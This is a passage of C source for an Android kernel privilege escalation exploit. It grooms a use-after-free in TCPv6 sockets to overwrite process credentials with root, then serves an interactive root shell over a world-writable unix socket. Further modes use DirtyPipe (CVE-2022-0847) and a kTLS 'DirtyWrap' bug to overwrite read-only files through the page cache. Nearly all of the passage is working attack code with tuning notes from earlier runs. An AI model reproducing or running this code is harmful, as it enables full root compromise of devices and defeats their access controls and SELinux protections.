		}
		fprintf(stderr, "dwrap: race setup failed\n");
		return 1;
	}
	fprintf(stderr, "dwrap: gave up after20000 iterations\n");
	return 1;
}

/* "rootserver" mode: runs with the injected daemon's full capabilities. */
static int cc_run_rootserver(void)
{
	char buf[4096];
	struct sockaddr_un addr;
	int fd, s, c;
	ssize_t got;
	pid_t p;

	fd = open(CC_MARKER_PATH, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC,
		  0644);
	if (fd >= 0) {
		static const char hdr[] = "u466 ROOT SERVER\n";
		int pfd;

		(void)write(fd, hdr, sizeof(hdr) - 1);
		pfd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
		if (pfd >= 0) {
			got = read(pfd, buf, sizeof(buf) - 1);
			if (got > 0) {
				char *p, *e;

				buf[got] = 0;
				p = strstr(buf, "CapEff:");
				if (p) {
					e = strchr(p, '\n');
					if (e)
						(void)write(fd, p,
							    (size_t)(e - p + 1));
				}
			}
			close(pfd);
		}
		/* proof: DAC_OVERRIDE read of a system-owned 0600 file */
		pfd = open("/data/system/users/0.xml", O_RDONLY | O_CLOEXEC);
		if (pfd >= 0) {
			static const char tag[] = "0.xml bytes: ";

			got = read(pfd, buf, 160);
			(void)write(fd, tag, sizeof(tag) - 1);
			if (got > 0)
				(void)write(fd, buf, (size_t)got);
			(void)write(fd, "\n", 1);
			close(pfd);
		}
		(void)close(fd);
	}

	(void)signal(SIGCHLD, SIG_IGN);
	unlink(CC_SOCK_PATH);
	s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (s < 0) {
		perror("[u466] socket");
		return 1;
	}
	memset(&addr, 0, sizeof(addr));
	addr.sun_family = AF_UNIX;
	(void)snprintf(addr.sun_path, sizeof(addr.sun_path), "%s",
		       CC_SOCK_PATH);
	if (bind(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
		/*
		 * SELinux can deny sock_file creation in shell_data_file
		 * while enforcing; fall back to an abstract namespace socket
		 * (no filesystem node, so no sock_file permission needed).
		 */
		memset(&addr, 0, sizeof(addr));
		addr.sun_family = AF_UNIX;
		memcpy(addr.sun_path + 1, "u466", 4);
		if (bind(s, (struct sockaddr *)&addr,
			 (socklen_t)(offsetof(struct sockaddr_un, sun_path) +
				     5)) < 0) {
			perror("[u466] bind");
			close(s);
			return 1;
		}
	}
	(void)chmod(CC_SOCK_PATH, 0666);
	if (listen(s, 4) < 0) {
		perror("[u466] listen");
		close(s);
		return 1;
	}
	for (;;) {
		char *args[] = { (char *)"sh", (char *)"-i", NULL };
		char *env[] = {
			(char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
			(char *)"HOME=/", NULL
		};

		c = accept(s, NULL, NULL);
		if (c < 0)
			continue;
		p = fork();
		if (p == 0) {
			(void)dup2(c, 0);
			(void)dup2(c, 1);
			(void)dup2(c, 2);
			if (c > 2)
				close(c);
			close(s);
			execve(CC_SHELL_PATH, args, env);
			execve("/system/bin/sh", args, env);
			_exit(127);
		}
		close(c);
	}
	return 0;
}

/* "connect" mode: interactive root shell through the unix socket. */
static int cc_connect_relay(void)
{
	struct sockaddr_un addr;
	char buf[4096];
	ssize_t n;
	fd_set rfds;
	int s = -1, i;

	for (i = 0; i < 50 && s < 0; i++) {
		s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (s < 0) {
			cc_sleep_us(100000);
			continue;
		}
		memset(&addr, 0, sizeof(addr));
		addr.sun_family = AF_UNIX;
		(void)snprintf(addr.sun_path, sizeof(addr.sun_path), "%s",
			       CC_SOCK_PATH);
		if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
			/* abstract-namespace fallback (see rootserver) */
			memset(&addr, 0, sizeof(addr));
			addr.sun_family = AF_UNIX;
			memcpy(addr.sun_path + 1, "u466", 4);
			if (connect(s, (struct sockaddr *)&addr,
				    (socklen_t)(offsetof(struct sockaddr_un,
							 sun_path) + 5)) < 0) {
				close(s);
				s = -1;
				cc_sleep_us(100000);
			}
		}
	}
	if (s < 0) {
		fprintf(stderr, "[u466] cannot connect to %s\n", CC_SOCK_PATH);
		return -1;
	}
	fprintf(stderr, "[u466] root shell attached (ctrl-D exits)\n");
	for (;;) {
		FD_ZERO(&rfds);
		FD_SET(0, &rfds);
		FD_SET(s, &rfds);
		if (select(s + 1, &rfds, NULL, NULL, NULL) < 0) {
			if (errno == EINTR)
				continue;
			break;
		}
		if (FD_ISSET(0, &rfds)) {
			n = read(0, buf, sizeof(buf));
			if (n <= 0)
				break;
			if (write(s, buf, (size_t)n) != n)
				break;
		}
		if (FD_ISSET(s, &rfds)) {
			n = read(s, buf, sizeof(buf));
			if (n <= 0)
				break;
			if (write(1, buf, (size_t)n) != n)
				break;
		}
	}
	close(s);
	return 0;
}

static void *cc_victim_main(void *opaque)
{
	struct cc_victim_arg *arg = opaque;
	int phase;

	arg->tid = (int)syscall(SYS_gettid);
	cc_pin_cpu(arg->index % CC_TARGET_CPUS);
	(void)cc_cred_alloc();
	atomic_store(&arg->ready, 1);
	atomic_store(&g_shared->victims_pinned,
		     atomic_load(&g_shared->victims_pinned) + 1);
	/*
	 * Poll intervals are deliberately long (50-100ms): thousands of
	 * threads waking every 200us drove the phone's load average past
	 * 1000 and starved the exploit itself (run 2 lesson).
	 */
	while (!atomic_load(&arg->release_first)) {
		if (atomic_load(&arg->stop) || atomic_load(&g_shared->stop))
			_exit(0);
		cc_sleep_us(100000 + (long)(arg->index % 97) * 3000);
	}
	atomic_store(&g_shared->victims_ready,
		     atomic_load(&g_shared->victims_ready) + 1);
	for (;;) {
		phase = atomic_load(&g_shared->credential_round_phase);
		if (phase == 1)
			break;
		if (atomic_load(&arg->stop))
			_exit(0);
		cc_sleep_us(50000 + (long)(arg->index % 97) * 3000);
	}
	(void)cc_cred_alloc();
	atomic_store(&g_shared->credential_allocations_completed,
		     atomic_load(&g_shared->credential_allocations_completed) + 1);
	while (!atomic_load(&g_shared->probe_gate))
		cc_sleep_us(50000);
	/*
	 * Post-corruption loop: sleep only.  No uid-mapping syscalls are
	 * allowed here — a cred+128 hit leaves user_ns NULL and getuid(),
	 * setfsuid() or a self-read of /proc/self/status would panic.
	 * The main thread finds the winner by cross-reading our status.
	 */
	for (;;) {
		if (atomic_load(&arg->stop) || atomic_load(&g_shared->stop))
			_exit(0);
		if (atomic_load(&arg->won))
			break;
		cc_sleep_us(50000 + (long)(arg->index % 97) * 3000);
	}
	/*
	 * Winner: main confirmed our reported uid is 0, which only the
	 * cred+0 slot produces — user_ns is intact, so id syscalls are safe.
	 */
	(void)setresgid(0, 0, 0);
	(void)setresuid(0, 0, 0);
	atomic_store(&g_shared->id_zero_rounds, 1);
	(void)cc_selinux_post();
	if (cc_ptrace_finish() == 0) {
		atomic_store(&g_shared->finish_state, 1);
	} else {
		atomic_store(&g_shared->finish_state, 2);
		/* fallback: interactive uid0 shell (no full caps) */
		cc_become_root_shell();
	}
	for (;;)
		pause();
	return NULL;
}

static int cc_map_reserve(int count, int **out)
{
	int *fds = calloc((size_t)count, sizeof(*fds));
	int i;

	if (!fds)
		return -ENOMEM;
	for (i = 0; i < count; i++) {
		struct sockaddr_in6 addr;
		int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

		fds[i] = -1;
		if (fd < 0)
			break;
		memset(&addr, 0, sizeof(addr));
		addr.sin6_family = AF_INET6;
		addr.sin6_addr = in6addr_loopback;
		if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) ||
		    listen(fd, 1)) {
			close(fd);
			break;
		}
		fds[i] = fd;
	}
	*out = fds;
	return i;
}

static void cc_release_reserve(int *fds, int from, int to)
{
	int i;

	for (i = from; i < to; i++) {
		if (fds[i] >= 0) {
			close(fds[i]);
			fds[i] = -1;
		}
	}
}



static void cc_become_root_shell(void)
{
	char *args[] = { (char *)"sh", (char *)"-i", NULL };
	char *env[] = { (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
			(char *)"HOME=/", NULL };

	(void)cc_selinux_post();
	(void)setresgid(0, 0, 0);
	(void)setresuid(0, 0, 0);
	execve(CC_SHELL_PATH, args, env);
	execve("/system/bin/sh", args, env);
	_exit(127);
}


/* print one /proc/slabinfo line: reveals whether freed TCPv6 pages were
 * actually released and whether phase1 claimed NEW cred pages */
static void cc_slab_line(const char *want)
{
	char line[256];
	FILE *f = fopen("/proc/slabinfo", "r");

	if (!f)
		return;
	while (fgets(line, sizeof(line), f)) {
		if (strncmp(line, want, strlen(want)) == 0 &&
		    (line[strlen(want)] == ' ' || line[strlen(want)] == ':')) {
			fprintf(stderr, "[u466] slab %s", line);
			break;
		}
	}
	fclose(f);
}


/* current active-object count of the TCPv6 cache (-1 on error) */
/* print the /proc/net line containing a hex port (e.g. "550A"), if any */
static void cc_port_line(const char *path, const char *hexport)
{
	char line[512];
	FILE *f = fopen(path, "r");

	if (!f)
		return;
	while (fgets(line, sizeof(line), f)) {
		if (strcasestr(line, hexport)) {
			fprintf(stderr, "[u466] %s: %s", path, line);
			break;
		}
	}
	fclose(f);
}

static int cc_tcp6_active(void)
{
	char line[256];
	int active = -1;
	FILE *f = fopen("/proc/slabinfo", "r");

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (strncmp(line, "TCPv6 ", 6) == 0) {
			sscanf(line, "%*s %d", &active);
			break;
		}
	}
	fclose(f);
	return active;
}

/*
 * Wait until the freed parent sockets have actually been destroyed.
 * Under our own load (thousands of waking children) RCU callbacks are
 * starved and a plain sleep is not enough: runs 9-11 showed parents
 * still active >4s after close, so the claim sweep always beat the cred
 * burst to the pages and every histogram came back all-2000.
 */
/* TCPv6 num_objs (slab count): the reliable metric — active_objs is
 * blind to cpu-slab allocations (proven by socktest: +20 sockets moved
 * nothing) while num only drops when whole slabs are released. */
static int cc_tcp6_num(void)
{
	char line[256];
	int num = -1;
	FILE *f = fopen("/proc/slabinfo", "r");

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (strncmp(line, "TCPv6 ", 6) == 0) {
			sscanf(line, "%*s %*d %d", &num);
			break;
		}
	}
	fclose(f);
	return num;
}

/*
 * Wait until the freed parent sockets' SLABS have been released:
 * require >=min_ms since close AND the slab count stable for quiet_ms.
 * Under load the release takes ~4s (run 7: 94->53 slabs during phase1),
 * and firing before that means the writes land in still-free memory —
 * benign but invisible, which is exactly what every histogram showed.
 */
static int cc_wait_tcp6_drained(int min_ms, int quiet_ms, int timeout_ms)
{
	int elapsed = 0, last = cc_tcp6_num(), stable = 0;

	for (;;) {
		int n = cc_tcp6_num();

		if (n == last)
			stable += 100;
		else {
			stable = 0;
			last = n;
		}
		if (elapsed >= min_ms && stable >= quiet_ms)
			return n;
		if (elapsed >= timeout_ms) {
			fprintf(stderr,
				"[u466] tcp6 drain TIMEOUT num=%d after %dms\n",
				n, elapsed);
			return n;
		}
		cc_sleep_us(100000);
		elapsed += 100;
	}
}

static int cc_run_attempt(const struct cc_profile *profile)
{
	struct cc_victim_arg *victims = NULL;
	int *parent_fds = NULL;
	int *child2_fds = NULL;
	int *reserve = NULL;
	void *pressure = NULL;
	size_t pressure_bytes;
	int created = 0;
	int made = 0;
	int i, reserve_count;
	int tcp6_baseline = 0;
	int ret = -1;
	void *claim = NULL;
	size_t claim_bytes;
	int spray[CC_SPRAY_COUNT];
	int spray_count = 0;

	pressure_bytes = (size_t)CC_LATE_PRESSURE_MIB * 1024U * 1024U;
	/* fresh shared state per attempt */
	atomic_store(&g_shared->victims_pinned, 0);
	atomic_store(&g_shared->victims_ready, 0);
	atomic_store(&g_shared->credential_round_phase, 0);
	atomic_store(&g_shared->credential_allocations_completed, 0);
	atomic_store(&g_shared->probe_gate, 0);
	atomic_store(&g_shared->chain_done, 0);
	atomic_store(&g_shared->chain_errno, 0);
	atomic_store(&g_shared->chain_armed, 0);
	atomic_store(&g_shared->root_read_ok, 0);
	atomic_store(&g_shared->winner_pid, 0);
	atomic_store(&g_shared->stop, 0);
	atomic_store(&g_shared->id_zero_rounds, 0);
	atomic_store(&g_shared->finish_state, 0);

	/*
	 * Victim state lives in a shared mapping: victims are forked child
	 * processes, not threads.  Static-glibc pthread_create collapses to
	 * single-digit creations per second beyond ~3000 threads (run 4
	 * lesson), while fork stays ~1ms — and every fork naturally copies
	 * the cred, which is exactly what the cross-cache spray needs.
	 */
	victims = mmap(NULL, (size_t)profile->victims * sizeof(*victims),
		       PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS,
		       -1, 0);
	parent_fds = calloc(CC_TRIGGER_COUNT, sizeof(int));
	child2_fds = calloc(CC_TRIGGER_COUNT, sizeof(int));
	if (victims == MAP_FAILED) {
		victims = NULL;
		goto out;
	}
	memset(victims, 0, (size_t)profile->victims * sizeof(*victims));
	if (!parent_fds || !child2_fds)
		goto out;
	for (i = 0; i < CC_TRIGGER_COUNT; i++) {
		parent_fds[i] = -1;
		child2_fds[i] = -1;
	}

	pressure = cc_pressure_alloc(pressure_bytes);
	if (pressure)
		/* keep forked children's page tables small */
		(void)madvise(pressure, pressure_bytes, MADV_DONTFORK);
	reserve_count = cc_map_reserve(CC_FLUSH_COUNT, &reserve);

	/* fill TCPv6 partial slabs (held open through firing) */
	spray_count = 0;
	for (i = 0; i < CC_SPRAY_COUNT; i++) {
		int s = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

		if (s < 0)
			break;
		spray[spray_count++] = s;
	}
	fprintf(stderr, "[u466] tcp6 pre-spray=%d\n", spray_count);

	for (i = 0; i < profile->victims; i++) {
		pid_t p;

		victims[i].index = i;
		atomic_init(&victims[i].ready, 0);
		atomic_init(&victims[i].release_first, 0);
		atomic_init(&victims[i].stop, 0);
		atomic_init(&victims[i].won, 0);
		victims[i].tid = 0;
		p = fork();
		if (p == 0) {
			int fd;

			/*
			 * Drop every inherited fd: parent closes of the
			 * trigger sockets must be the last reference or the
			 * UAF write never fires.  close_range (one syscall,
			 * kernel >=5.9) instead of 4093 close()s — the loop
			 * x12000 children drove load past 5000 (run 7 lesson).
			 */
			if (syscall(436, 3, ~0U, 0) != 0) {
				for (fd = 3; fd < 4096; fd++)
					close(fd);
			}
			cc_victim_main(&victims[i]);
			_exit(0);
		}
		if (p < 0) {
			fprintf(stderr, "[u466] fork failed at %d: %s\n",
				i, strerror(errno));
			break;
		}
		victims[i].tid = (int)p;
		created++;
	}
	if (!created)
		goto out;
	if (created < profile->victims / 2)
		goto out;
	fprintf(stderr, "[u466] p1 victims=%d\n", created);
	for (i = 0; i < created; i++) {
		int t;

		for (t = 0; !atomic_load(&victims[i].ready); t++) {
			if (t >= 6000) {
				fprintf(stderr,
					"[u466] ready TIMEOUT at idx=%d/%d\n",
					i, created);
				goto out;
			}
			if ((t % 100) == 99)
				fprintf(stderr,
					"[u466] waiting ready idx=%d/%d\n",
					i, created);
			cc_sleep_us(10000);
		}
	}
	for (i = 0; i < created; i++)
		atomic_store(&victims[i].release_first, 1);
	cc_sleep_us(100000);

	tcp6_baseline = cc_tcp6_active();
	for (i = 0; i < CC_TRIGGER_COUNT; i++) {
		if (cc_make_trigger((uint16_t)(CC_BASE_PORT + i),
				    &parent_fds[i], &child2_fds[i])) {
			fprintf(stderr, "[u466] trigger %d failed: %s\n",
				i, strerror(errno));
			break;
		}
		made++;
	}
	if (made < 16)
		goto out;
	fprintf(stderr, "[u466] triggers=%d\n", made);
	for (i = 0; i < made; i++) {
		if (parent_fds[i] >= 0) {
			close(parent_fds[i]);
			parent_fds[i] = -1;
		}
	}
	fprintf(stderr, "[u466] pre-close tcp6 num=%d\n", cc_tcp6_num());
	/* minimum RCU grace, then release the reserve sockets too ... */
	cc_sleep_us(1000000);
	cc_release_reserve(reserve, 0, reserve_count);
	free(reserve);
	reserve = NULL;
	/* ... and WAIT until the slab proves the parents were destroyed:
	 * only then may phase1 claim those pages (adaptive, up to +20s) */
	{
		int drained = cc_wait_tcp6_drained(6000, 2000, 15000);

		fprintf(stderr,
			"[u466] after-drain tcp6 num=%d (baseline active was %d)\n",
			drained, tcp6_baseline);
		cc_slab_line("pid");
	}
	fprintf(stderr, "[u466] pre-phase1 ");
	cc_slab_line("kmalloc-192");
	/*
	 * pressure stays mapped on purpose: a starved page allocator forces
	 * the phase1 cred burst and the claim sweep onto the just-freed
	 * parent pages instead of the 220MiB pressure pool (unmapping it
	 * here previously buried the target pages under 56k fresh ones and
	 * the sweep — not the creds — claimed them: run 7, ret=-1).
	 *
	 * phase1: every child allocates a fresh cred NOW — a burst of
	 * `created` live cred objects pulls the just-freed pages out of the
	 * allocator (LIFO) within a couple of seconds, instead of the old
	 * sequential groom which took 30-60s and raced the system for them.
	 */
	fprintf(stderr, "[u466] pre-phase1 ");
	cc_slab_line("pid");
	cc_slab_line("kmalloc-192");
	atomic_store(&g_shared->credential_round_phase, 1);
	for (i = 0; i < 1000 &&
	     atomic_load(&g_shared->credential_allocations_completed) < created;
	     i++)
		cc_sleep_us(10000);
	fprintf(stderr, "[u466] phase1 cred allocs=%d/%d\n",
		atomic_load(&g_shared->credential_allocations_completed),
		created);
	fprintf(stderr, "[u466] post-phase1 ");
	cc_slab_line("pid");
	cc_slab_line("kmalloc-192");
	cc_slab_line("TCPv6");
	atomic_store(&g_shared->probe_gate, 1);
	cc_sleep_us(100000);

	/*
	 * Claim every freed TCPv6 page that cred_jar did not take, with our
	 * own anonymous memory.  The blind 16-byte NULL write is harmless in
	 * our own pages (already zero) and designed-safe in cred pages; this
	 * keeps it out of unrelated kernel objects (dentries, skbs, ...),
	 * which is what panicked the first run.
	 */
	claim_bytes = (size_t)CC_CLAIM_MIB * 1024U * 1024U;
	claim = mmap(NULL, claim_bytes, PROT_READ | PROT_WRITE,
		     MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
	if (claim == MAP_FAILED) {
		claim = NULL;
		fprintf(stderr, "[u466] claim sweep FAILED (continuing)\n");
	} else {
		madvise(claim, claim_bytes, MADV_NOHUGEPAGE);
		/* fill with a pattern: a UAF write that lands in our own
		 * pages shows up as a 16-byte zero run afterwards, telling
		 * us exactly which pages the writes hit */
		memset(claim, 0x41, claim_bytes);
		fprintf(stderr, "[u466] claim sweep ok (%d MiB, patterned)\n",
			CC_CLAIM_MIB);
	}
	fprintf(stderr, "[u466] firing\n");

	/* fire the writes by closing children directly, scanning as we go */
	for (i = 0; i < made; i++) {
		int w;

		if (child2_fds[i] >= 0) {
			close(child2_fds[i]);
			child2_fds[i] = -1;
		}
		cc_sleep_us(CC_TRIGGER_INTERVAL_US);
		if (atomic_load(&g_shared->winner_pid))
			break;
		if ((i & 255) != 255)
			continue;
		w = cc_find_winner(victims, created);
		if (w >= 0) {
			fprintf(stderr, "[u466] WINNER pid=%d idx=%d\n",
				victims[w].tid, w);
			atomic_store(&g_shared->winner_pid,
				     victims[w].tid);
			atomic_store(&victims[w].won, 1);
			break;
		}
	}
	for (i = 0; i < 60 && !atomic_load(&g_shared->winner_pid); i++) {
		int w = cc_find_winner(victims, created);

		if (w >= 0) {
			fprintf(stderr, "[u466] WINNER pid=%d idx=%d\n",
				victims[w].tid, w);
			atomic_store(&g_shared->winner_pid,
				     victims[w].tid);
			atomic_store(&victims[w].won, 1);
			break;
		}
		cc_sleep_us(20000);
	}
	if (!atomic_load(&g_shared->winner_pid)) {
		/* diagnostic: histogram of every child's reported uid —
		 * reveals whether writes hit creds at all (uid0 hits),
		 * missed (all 2000), or corrupted something else */
		int n0 = 0, n2000 = 0, nother = 0, nread = 0, shown = 0;
		char sample[256];

		for (i = 0; i < created; i++) {
			uid_t u = (uid_t)-1;

			if (victims[i].tid <= 0)
				continue;
			if (cc_status_uid((pid_t)victims[i].tid, &u) != 0)
				continue;
			nread++;
			if (u == 0)
				n0++;
			else if (u == 2000)
				n2000++;
			else {
				nother++;
				if (shown < 5) {
					snprintf(sample, sizeof(sample),
						 "pid=%d uid=%d",
						 victims[i].tid, (int)u);
					fprintf(stderr, "[u466] odd: %s\n",
						sample);
					shown++;
				}
			}
		}
		fprintf(stderr,
			"[u466] uid histogram: uid0=%d uid2000=%d other=%d read=%d/%d\n",
			n0, n2000, nother, nread, created);
	}
	if (claim) {
		/* where did the writes land? count 16-byte zero runs in our
		 * patterned sweep (0x41 -> 0x00) */
		size_t off, hits = 0, shown = 0;
		unsigned char *c = claim;

		for (off = 0; off + 16 <= claim_bytes; off += 8) {
			size_t k;

			for (k = 0; k < 16; k++)
				if (c[off + k] != 0)
					break;
			if (k == 16) {
				if (shown < 8) {
					fprintf(stderr,
						"[u466] sweep write-hit at MiB=%lu\n",
						(unsigned long)(off >> 20));
					shown++;
				}
				hits++;
				off += 8;
			}
		}
		fprintf(stderr, "[u466] sweep write-hits=%lu\n",
			(unsigned long)hits);
	}
	if (atomic_load(&g_shared->winner_pid)) {
		/* wait for the winner child to finish ptrace / soft-root */
		for (i = 0; i < 3000 &&
		     !atomic_load(&g_shared->finish_state); i++)
			cc_sleep_us(20000);
	}
	ret = atomic_load(&g_shared->winner_pid) ? 0 : -1;
out:
	if (reserve) {
		cc_release_reserve(reserve, 0, reserve_count);
		free(reserve);
	}
	/*
	 * Close remaining sockets while the claim sweep is still mapped:
	 * every pending close fires its UAF write, and by this point all
	 * freed pages are owned either by cred_jar or by our sweep.
	 */
	for (i = 0; i < CC_TRIGGER_COUNT; i++) {
		if (parent_fds[i] >= 0)
			close(parent_fds[i]);
		if (child2_fds[i] >= 0)
			close(child2_fds[i]);
	}
	for (i = 0; i < spray_count; i++)
		close(spray[i]);
	for (i = 0; i < created; i++)
		atomic_store(&victims[i].stop, 1);
	atomic_store(&g_shared->stop, 1);
	/*
	 * Reap victim children.  A winner child never exits (it pauses in
	 * finish_state handling, or execs a shell), so this loop simply
	 * times out with it still alive — by design.
	 */
	cc_sleep_us(400000);
	{
		int idle = 0;

		for (;;) {
			pid_t p = waitpid(-1, NULL, WNOHANG);

			if (p < 0)
				break; /* no children left */
			if (p > 0) {
				idle = 0;
				continue;
			}
			/* children alive but none exited: a winner child
			 * pauses forever by design, so bound the wait */
			if (++idle > 300)
				break;
			cc_sleep_us(10000);
		}
	}
	/* victims mapping intentionally not unmapped: children may still
	 * reference it (a few tens of KB per attempt) */
	free(parent_fds);
	free(child2_fds);
	if (pressure) {
		munmap(pressure, pressure_bytes);
		pressure = NULL;
	}
	if (claim) {
		munmap(claim, claim_bytes);
		claim = NULL;
	}
	fprintf(stderr, "[u466] attempt done ret=%d\n", ret);
	return ret;
}

int main(int argc, char **argv)
{
	int attempt;

	setvbuf(stdout, NULL, _IONBF, 0);
	if (argc > 1 && strcmp(argv[1], "socktest3") == 0) {
		/* hold20 sockets open for8s so an external reader can verify
		 * the slab counts independently; also report what the
		 * sockets actually are (domain/protocol/type) */
		int fds[20], i, ok = 0, dom = -1, proto = -1, typ = -1;
		socklen_t sl;

		for (i = 0; i < 20; i++) {
			fds[i] = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
			if (fds[i] >= 0)
				ok++;
		}
		if (ok > 0) {
			sl = sizeof(dom);
			getsockopt(fds[0], SOL_SOCKET, SO_DOMAIN, &dom, &sl);
			sl = sizeof(proto);
			getsockopt(fds[0], SOL_SOCKET, SO_PROTOCOL, &proto, &sl);
			sl = sizeof(typ);
			getsockopt(fds[0], SOL_SOCKET, SO_TYPE, &typ, &sl);
		}
		fprintf(stderr,
			"[u466] socktest3 open=%d domain=%d proto=%d type=%d pid=%d HOLDING8s\n",
			ok, dom, proto, typ, (int)getpid());
		fflush(stderr);
		cc_sleep_us(8000000);
		fprintf(stderr, "[u466] socktest3 releasing\n");
		for (i = 0; i < 20; i++)
			if (fds[i] >= 0)
				close(fds[i]);
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "socktest2") == 0) {
		/* cross-check slabinfo against sockstat6 and find every
		 * cache with 2880-byte objects (tcp6_sock may live elsewhere) */
		char line[512];
		FILE *f;
		int fds[20], i, ok = 0;

		fprintf(stderr, "[u466] == BEFORE ==\n");
		f = fopen("/proc/net/sockstat6", "r");
		if (f) {
			while (fgets(line, sizeof(line), f))
				if (!strncmp(line, "TCP6", 4))
					fprintf(stderr, "[u466] %s", line);
			fclose(f);
		}
		f = fopen("/proc/slabinfo", "r");
		if (f) {
			while (fgets(line, sizeof(line), f))
				if (strstr(line, "2880"))
					fprintf(stderr, "[u466] %s", line);
			fclose(f);
		}
		for (i = 0; i < 20; i++) {
			fds[i] = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
			if (fds[i] >= 0)
				ok++;
		}
		fprintf(stderr, "[u466] == AFTER20 SOCKETS (open=%d) ==\n", ok);
		f = fopen("/proc/net/sockstat6", "r");
		if (f) {
			while (fgets(line, sizeof(line), f))
				if (!strncmp(line, "TCP6", 4))
					fprintf(stderr, "[u466] %s", line);
			fclose(f);
		}
		f = fopen("/proc/slabinfo", "r");
		if (f) {
			while (fgets(line, sizeof(line), f))
				if (strstr(line, "2880"))
					fprintf(stderr, "[u466] %s", line);
			fclose(f);
		}
		for (i = 0; i < 20; i++)
			if (fds[i] >= 0)
				close(fds[i]);
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "socktest") == 0) {
		/* counter sanity:20 raw AF_INET6 stream sockets must move
		 * the TCPv6 active count by +20 */
		int fds[20];
		int before, after, i, ok = 0;

		before = cc_tcp6_active();
		for (i = 0; i < 20; i++) {
			fds[i] = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
			if (fds[i] >= 0)
				ok++;
		}
		after = cc_tcp6_active();
		fprintf(stderr, "[u466] socktest open=%d tcp6 %d -> %d (expect +%d)\n",
			ok, before, after, ok);
		for (i = 0; i < 20; i++)
			if (fds[i] >= 0)
				close(fds[i]);
		cc_sleep_us(1500000);
		fprintf(stderr, "[u466] socktest after close: tcp6 %d\n",
			cc_tcp6_active());
		return 0;
	}
	if (argc > 1 && strcmp(argv[1], "sockprobe") == 0) {
		/*
		 * Connect to the payload's abstract probe socket \0u466p and
		 * report whether a payload child answers (writes 'P').
		 * exit 0 = payload confirmed running as root.
		 */
		int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
		struct sockaddr_un a;
		char b;
		ssize_t n;

		if (s < 0) {
			perror("sockprobe:socket");
			return 2;
		}
		memset(&a, 0, sizeof(a));
		a.sun_family = AF_UNIX;
		memcpy(a.sun_path + 1, "u466p", 5);
		if (connect(s, (struct sockaddr *)&a,
			    (socklen_t)(offsetof(struct sockaddr_un, sun_path) +
					6)) < 0) {
			fprintf(stderr, "sockprobe: no payload socket (%s)\n",
				strerror(errno));
			close(s);
			return 1;
		}
		n = read(s, &b, 1);
		close(s);
		if (n == 1 && b == 'P') {
			fprintf(stderr, "sockprobe: PAYLOAD ALIVE (root)\n");
			return 0;
		}
		fprintf(stderr, "sockprobe: connected but no answer\n");
		return 1;
	}
	/*
	 * ktlstest — verify CVE-2026-145930 preconditions: unprivileged kTLS
	 * (TCP_ULP + TLS_TX) on a loopback self-connect. Read-only, safe.
	 */
	if (argc > 1 && strcmp(argv[1], "ktlstest") == 0) {
		int s, r;
		char info[40];
		struct sockaddr_in a;
		socklen_t al = sizeof(a);

		s = socket(AF_INET, SOCK_STREAM, 0);
		if (s < 0) {
			perror("ktlstest:socket");
			return 1;
		}
		memset(&a, 0, sizeof(a));
		a.sin_family = AF_INET;
		a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
		if (bind(s, (struct sockaddr *)&a, sizeof(a)) != 0) {
			perror("ktlstest:bind");
			return 1;
		}
		if (getsockname(s, (struct sockaddr *)&a, &al) != 0) {
			perror("ktlstest:getsockname");
			return 1;
		}
		r = connect(s, (struct sockaddr *)&a, sizeof(a));
		fprintf(stderr, "ktlstest: self-connect %s\n",
			r == 0 ? "OK" : strerror(errno));
		if (r != 0)
			return 1;
		r = setsockopt(s, 6, 31, "tls", 4);	/* SOL_TCP, TCP_ULP */
		fprintf(stderr, "ktlstest: TCP_ULP=tls %s\n",
			r == 0 ? "OK" : strerror(errno));
		if (r != 0) {
			close(s);
			return 1;
		}
		memset(info, 0, sizeof(info));
		info[0] = 0x03;			/* TLS1.2 (u16 LE) */
		info[1] = 0x03;
		info[2] = 51;			/* TLS_CIPHER_AES_GCM_128 */
		r = setsockopt(s, 282, 1, info, sizeof(info)); /* SOL_TLS, TLS_TX */
		fprintf(stderr, "ktlstest: TLS_TX %s\n",
			r == 0 ? "OK (kTLS armed - DirtyWrap precondition met)"
			       : strerror(errno));
		close(s);
		return r == 0 ? 0 : 1;
	}

	/*
	 * dwrap <target> <srcfile> <offset>
	 * CVE-2026-145930 (DirtyWrap): write srcfile bytes at <offset> of
	 * <target> THROUGH THE PAGE CACHE ONLY (kTLS sk_msg cursor bug).
	 * Target must be opened O_RDONLY (readable); nothing touches disk.
	 * Restores via `setprop perf.drop_caches 3` (page eviction) or reboot.
	 *
	 * Port of sweetpotatohack/cve-2026-145930 poc/dirtywrap.py (MIT):
	 * deterministic route (>=6.5 splice_to_socket) then helper-thread
	 * race route (4.20..6.4, our5.10.43). Same syscall sequence.
	 */
	if (argc > 1 && strcmp(argv[1], "dwrap") == 0 && argc == 5) {
		return cc_dwrap(argv[2], argv[3],
				strtol(argv[4], NULL, 0));
	}

	if (argc > 1 && strcmp(argv[1], "dpipe") == 0 && argc == 5) {
		/*
		 * CVE-2022-0847 (DirtyPipe) write: overwrite
		 * [offset .. offset+len) of a shell-read-ONLY file through
		 * pipe-buffer PIPE_BUF_FLAG_CAN_MERGE.
		 *
		 * Constraints (enforced here):
		 *   - offset > 0 (byte at offset-1 is the splice anchor)
		 *   - write must not start on a page boundary and must fit in
